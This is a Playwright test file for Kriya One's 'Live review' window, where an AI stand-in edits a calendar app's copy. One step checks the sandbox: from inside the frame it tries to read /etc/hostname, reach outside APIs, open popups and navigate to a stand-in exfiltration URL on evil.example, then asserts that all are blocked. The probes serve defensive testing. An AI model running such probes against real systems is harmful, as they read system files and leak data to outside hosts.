import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import type { FrameLocator, Page } from 'playwright-core';
import { needsChromium } from './fixtures.ts';
import { kriyaOne } from './universe-one.ts';

// Live review as a person uses it, in a whole Kriya One with a stand-in for the AI (livereview-main.ts): from the icon's menu
// over changes, a tapped spot, undo and compare to Freeze and back. LR_SHOTS=<folder> keeps pictures.

const FIX = path.join(import.meta.dirname, 'fixtures', 'livereview', 'calendar');
const SHOTS = process.env.LR_SHOTS;

describe('Live review: the window', { skip: needsChromium }, () => {
  let k: Awaited<ReturnType<typeof kriyaOne>>;
  before(async () => {
    k = await kriyaOne({
      main: path.join(import.meta.dirname, 'livereview-main.ts'),
      prepare: (home) => {
        fs.cpSync(FIX, path.join(home, 'tools', 'calendar'), { recursive: true });
        fs.mkdirSync(path.join(home, 'tools', 'calendar', 'state'), { recursive: true });
        fs.writeFileSync(path.join(home, 'tools', 'calendar', 'state', 'events.json'), '[{"id":1,"title":"Dentist","day":4},{"id":2,"title":"Team lunch","day":18}]');
      },
    });
  });
  after(async () => void (await k?.close()));
  // Each step goes on from the one before: after a failed one the others would only wait for nothing.
  let failed = false;
  const step = (name: string, f: () => Promise<void>) => test(name, async (t) => {
    if (failed) return t.skip('a step before this one failed');
    try {
      await f();
    } catch (e) {
      failed = true;
      const p = k.ctx.pages().at(-1);
      console.error(`page: ${(await p?.evaluate(() => document.querySelector('.lr')?.textContent ?? document.body.innerText).catch(() => ''))?.slice(0, 700)}\nerrors: ${k.errors.join('; ')}\nKriya: ${k.log().slice(-1500)}`);
      if (SHOTS) await p?.screenshot({ path: path.join(SHOTS, 'failed.png') }).catch(() => {});
      throw e;
    }
  });
  const real = (f: string) => fs.readFileSync(path.join(k.home, 'tools', 'calendar', f), 'utf8');
  const shot = async (p: Page, name: string) => {
    if (!SHOTS) return;
    for (const colorScheme of ['light', 'dark'] as const) {
      await p.emulateMedia({ colorScheme, reducedMotion: 'reduce' });
      await p.waitForTimeout(250);
      await p.screenshot({ path: path.join(SHOTS, `${name}-${colorScheme}.png`) });
    }
    await p.emulateMedia({ colorScheme: 'light', reducedMotion: 'reduce' });
  };
  const desk = async () => {
    const p = await k.page('/universe');
    await p.waitForSelector('.dock [data-id="whiteboard"]');
    return p;
  };
  const icon = (p: Page) => p.locator('.d-ico', { hasText: 'Calendar' }).first();
  /** The button in the title bar of the app's own window. */
  const viaButton = async (p: Page, what: RegExp) => {
    await icon(p).dblclick();
    const w = p.locator('#win-tool-calendar');
    await w.locator('iframe').contentFrame().getByRole('heading').first().waitFor();
    await w.locator('[data-win="point"]').click();
    await p.getByRole('menuitem', { name: /^Send notes/ }).waitFor();
    await shot(p, '0-ways');
    await p.getByRole('menuitem', { name: what }).click();
  };
  const viaMenu = async (p: Page, what: string) => {
    await icon(p).click({ button: 'right' });
    await p.getByRole('menuitem', { name: what }).click();
  };
  const copy = (p: Page): FrameLocator => p.frameLocator('iframe.lr-stage').frameLocator('iframe:not(.behind)');
  const say = async (p: Page, t: string) => {
    await p.getByLabel('What should be different?').fill(t);
    await p.keyboard.press('Enter');
  };
  const change = (p: Page, t: string) => p.locator('.lr-c', { hasText: t }).first();
  const done = (p: Page, t: string, state = 'done') => p.locator(`.lr-c[data-state="${state}"]`, { hasText: t }).first().waitFor();
  /** Also right after the window became narrow: the parts move a moment later. */
  const fits = (p: Page) => p.waitForFunction(() => [...document.querySelectorAll('.lr, .lr-side, .lr-bar, dialog')].every((e) => e.scrollWidth <= e.clientWidth + 1 && e.getBoundingClientRect().right <= innerWidth + 1), null, { timeout: 5000 }).catch(() => assert.fail('something sticks out sideways'));

  step('from the icon to the copy; changes one after the other, on the same screen', async () => {
    const p = await desk();
    await viaButton(p, /^Live review/);
    await p.getByRole('heading', { name: 'Live review of Calendar' }).waitFor();
    await p.getByText('Claude · Opus 5.6').waitFor();
    await shot(p, '1-start');
    await p.getByText('Change', { exact: true }).click();
    await shot(p, '1b-start-ai');
    assert.equal(await p.getByRole('button', { name: 'Speak instead of typing' }).count(), 0);
    await p.getByRole('button', { name: 'Open the copy' }).click();
    await copy(p).getByText('Dentist').first().waitFor();
    assert.equal(await p.locator('.lr-badge').textContent(), 'Review copy');
    await copy(p).getByRole('button', { name: 'List' }).click();
    await say(p, 'replace style.css | font-size: 22px | font-size: 34px');
    await say(p, 'slow 1200 then replace index.html | <h1>Calendar</h1> | <h1>My days</h1>');
    await say(p, 'ask Which blue do you mean?');
    await shot(p, '2-working');
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
    assert.equal(await copy(p).locator('#list').isVisible(), true, 'it stays on the list');
    assert.equal(await copy(p).locator('h1').evaluate((e) => getComputedStyle(e).fontSize), '34px');
    await done(p, 'ask Which', 'asking');
    await p.getByLabel('Your answer to: Which blue do you mean?').fill('replace style.css | #112672 | #0b7285');
    await shot(p, '3-question');
    await p.keyboard.press('Enter');
    await done(p, 'ask Which');
    assert.match(real('index.html'), /<h1>Calendar/);
    await fits(p);
  });

  step('a tapped spot goes along; what the copy wants outside is held back and told', async () => {
    const p = k.ctx.pages().at(-1)!;
    // While a change is being made: two spots, one after the other, nothing waits for anything.
    const w = p.locator('.win.front');
    const tap = async (what: string, x = 10) => {
      const at = (await copy(p).locator(what).boundingBox())!;
      await p.mouse.click(at.x + x, at.y + 10);
      await p.locator('.pn-text:visible').waitFor();
    };
    await say(p, 'slow 1500 then replace app.js | // the calendar | // our calendar or else write c.txt | 1');
    await p.getByRole('button', { name: 'Tap a spot' }).click();
    await w.locator('.pn-bar').waitFor();
    await tap('h1');
    await p.locator('.pn-under', { hasText: /^“My days” heading$/ }).waitFor();
    await shot(p, '4a-tap');
    await p.keyboard.type('write a.txt | 1');
    await p.keyboard.press('Enter');
    await change(p, 'write a.txt').waitFor();
    assert.equal(await w.locator('.pn-pin').count(), 0, 'it was taken');
    const version = await p.locator('.lr-view').getAttribute('data-version');
    await tap('#to-list, button:has-text("List")');
    await p.locator('.pn-under', { hasText: /^“List” button$/ }).waitFor();
    await p.keyboard.type('write d.txt');
    await p.waitForFunction((v) => document.querySelector('.lr-view')!.getAttribute('data-version') !== v, version);
    await p.keyboard.type(' | 1');
    assert.equal(await p.locator('.pn-text').inputValue(), 'write d.txt | 1', 'the copy changed under the open comment, which stays');
    await p.keyboard.press('Enter');
    await done(p, 'write d.txt');
    // The rest of the window works meanwhile.
    await change(p, 'write d.txt').getByRole('button', { name: /^Undo/ }).click();
    await done(p, 'write d.txt', 'undone');
    await w.locator('.pn-bar').getByRole('button', { name: 'Done' }).click();
    await w.locator('.pn-bar').waitFor({ state: 'detached' });
    const saved = JSON.parse(fs.readFileSync(path.join(k.home, 'live-review', fs.readdirSync(path.join(k.home, 'live-review')).find((d) => /^[0-9a-f]+$/.test(d))!, 'review.json'), 'utf8'));
    const pin = saved.changes.find((c: any) => c.text === 'write a.txt | 1').pin;
    assert.deepEqual([pin.el.tag, pin.el.text], ['h1', 'My days'], 'the AI is told what was tapped');
    const r = await copy(p).locator('body').evaluate(async () => {
      const out: Record<string, unknown> = {};
      out.fetch = await fetch('https://api.example.com/x').then(() => 'went', () => 'held');
      out.popup = window.open('https://shop.example.com/') === null;
      out.kriya = await (window as any).UPA.send('hello').then(() => 'went', () => 'held');
      out.parent = (() => { try { return !!window.parent.document; } catch { return false; } })();
      out.files = (await fetch((window as any).UPA.url('/files?path=/etc/hostname'))).status;
      out.server = await fetch('api/publish').then((x) => x.json());
      return out;
    });
    assert.deepEqual([r.fetch, r.popup, r.kriya, r.parent, (r.server as any).sent, (r.server as any).key], ['held', true, 'held', false, false, false]);
    assert.equal(r.files, 403);
    await p.locator('.lr-held', { hasText: 'Held back:' }).waitFor();
    await p.locator('.lr-held').click();
    await p.getByRole('listitem').filter({ hasText: 'calendar.example.com' }).waitFor();
    await p.getByRole('listitem').filter({ hasText: 'api.example.com' }).waitFor();
    await shot(p, '4-held');
    await p.keyboard.press('Escape');
    // It can't lead its own frame to another site either.
    await copy(p).locator('body').evaluate(() => void (location.href = 'https://evil.example/?take=this'));
    await p.waitForTimeout(400);
    const url = await p.evaluate(() => [...(document.querySelector('iframe.lr-stage') as HTMLIFrameElement).contentDocument!.querySelectorAll('iframe')].length);
    assert.ok(url >= 1);
    assert.ok(!p.frames().some((f) => f.url().includes('evil.example')), 'it did not get there');
    await say(p, 'write b.txt | 1');
    await done(p, 'write b.txt');
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
  });

  step('compare, and undo of an early change with one that builds on it', async () => {
    const p = k.ctx.pages().at(-1)!;
    const cmp = p.getByRole('button', { name: 'Compare' });
    await cmp.focus();
    await p.keyboard.press('Space');
    await copy(p).getByRole('heading', { name: 'Calendar' }).waitFor();
    assert.equal(await p.locator('.lr-badge').textContent(), 'As it was before');
    await shot(p, '5-compare');
    await p.keyboard.press('Space');
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
    const b = (await cmp.boundingBox())!;
    await p.mouse.move(b.x + 5, b.y + 5);
    await p.mouse.down();
    await copy(p).getByRole('heading', { name: 'Calendar' }).waitFor();
    await p.waitForTimeout(400);
    await p.mouse.up();
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
    await say(p, 'replace style.css | font-size: 34px | font-size: 40px');
    await done(p, '34px | font-size: 40px');
    await change(p, 'font-size: 22px').getByRole('button', { name: /^Undo/ }).click();
    await p.getByText(/builds on this/).waitFor();
    await shot(p, '6-undo');
    await p.getByRole('button', { name: /^Take back/ }).click();
    await done(p, 'font-size: 22px', 'undone');
    await copy(p).locator('h1').waitFor();
    await p.waitForFunction(() => document.querySelectorAll('.lr-c[data-state="undone"]').length === 3);
  });

  step('closed and Kriya started again: it goes on where it was', async () => {
    let p = k.ctx.pages().at(-1)!;
    await p.getByRole('button', { name: 'Close Review: Calendar' }).click();
    await p.close();
    await k.restart();
    p = await desk();
    await viaMenu(p, 'Continue Live review');
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
    assert.equal(await p.locator('.lr-c[data-state="undone"]').count(), 3);
    await say(p, 'write start.mjs | throw new Error("no")');
    await done(p, 'throw new Error', 'failed');
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
  });

  step('on a phone', async () => {
    const p = k.ctx.pages().at(-1)!;
    await p.setViewportSize({ width: 390, height: 844 });
    await copy(p).getByRole('heading', { name: 'My days' }).waitFor();
    await fits(p);
    await shot(p, '7-phone');
    await p.locator('.lr-fold').click();
    await p.locator('.lr-list').waitFor();
    await fits(p);
    await shot(p, '8-phone-list');
    await p.locator('.lr-fold').click();
    await p.setViewportSize({ width: 1400, height: 860 });
  });

  step('Freeze and going back', async () => {
    const p = k.ctx.pages().at(-1)!;
    fs.appendFileSync(path.join(k.home, 'tools', 'calendar', 'app.js'), '\n// by someone else\n');
    await p.getByRole('button', { name: 'Freeze' }).click();
    await p.getByRole('heading', { name: 'Freeze this design?' }).waitFor({ timeout: 25_000 });
    await p.getByText(/The real app was changed since/).waitFor();
    await shot(p, '9-freeze');
    await p.getByRole('button', { name: 'Bring them in' }).click();
    await p.getByRole('button', { name: 'Freeze', exact: true }).last().waitFor({ timeout: 25_000 });
    await p.waitForFunction(() => !document.querySelector('dialog')?.textContent?.includes('was changed since') && !!document.querySelector('dialog'), undefined, { timeout: 25_000 });
    await p.setViewportSize({ width: 390, height: 844 });
    await shot(p, '10-phone-freeze');
    await fits(p);
    await p.setViewportSize({ width: 1400, height: 860 });
    await p.locator('dialog').getByRole('button', { name: 'Freeze' }).click();
    await p.getByText('Calendar has the new design.').waitFor({ timeout: 25_000 });
    assert.match(real('index.html'), /My days/);
    assert.match(real('app.js'), /by someone else/);
    assert.match(real('state/events.json'), /Dentist/);
    await p.locator('.lr').waitFor({ state: 'detached' });
    await viaMenu(p, 'Go back to the old version');
    await shot(p, '11-back');
    await p.getByRole('button', { name: 'Go back' }).click();
    await p.getByText('The old version is back.').waitFor({ timeout: 25_000 });
    assert.match(real('index.html'), /<h1>Calendar/);
    assert.deepEqual(k.errors, []);
  });

  step('one of Kriya’s own apps has no Live review, and says why', async () => {
    const p = k.ctx.pages().at(-1)!;
    await p.locator('#dock [data-id="files"]').click();
    await p.locator('#win-files [data-win="point"]').click();
    const live = p.getByRole('menuitem', { name: /^Live review/ });
    await live.waitFor();
    assert.equal(await live.getAttribute('aria-disabled'), 'true');
    assert.match((await live.textContent())!, /came with Kriya.*use Send notes/);
    await shot(p, '12-own-app');
    await p.getByRole('menuitem', { name: /^Send notes/ }).click();
    await p.locator('#win-files .pn-bar').waitFor();
    assert.deepEqual(k.errors, []);
  });
});
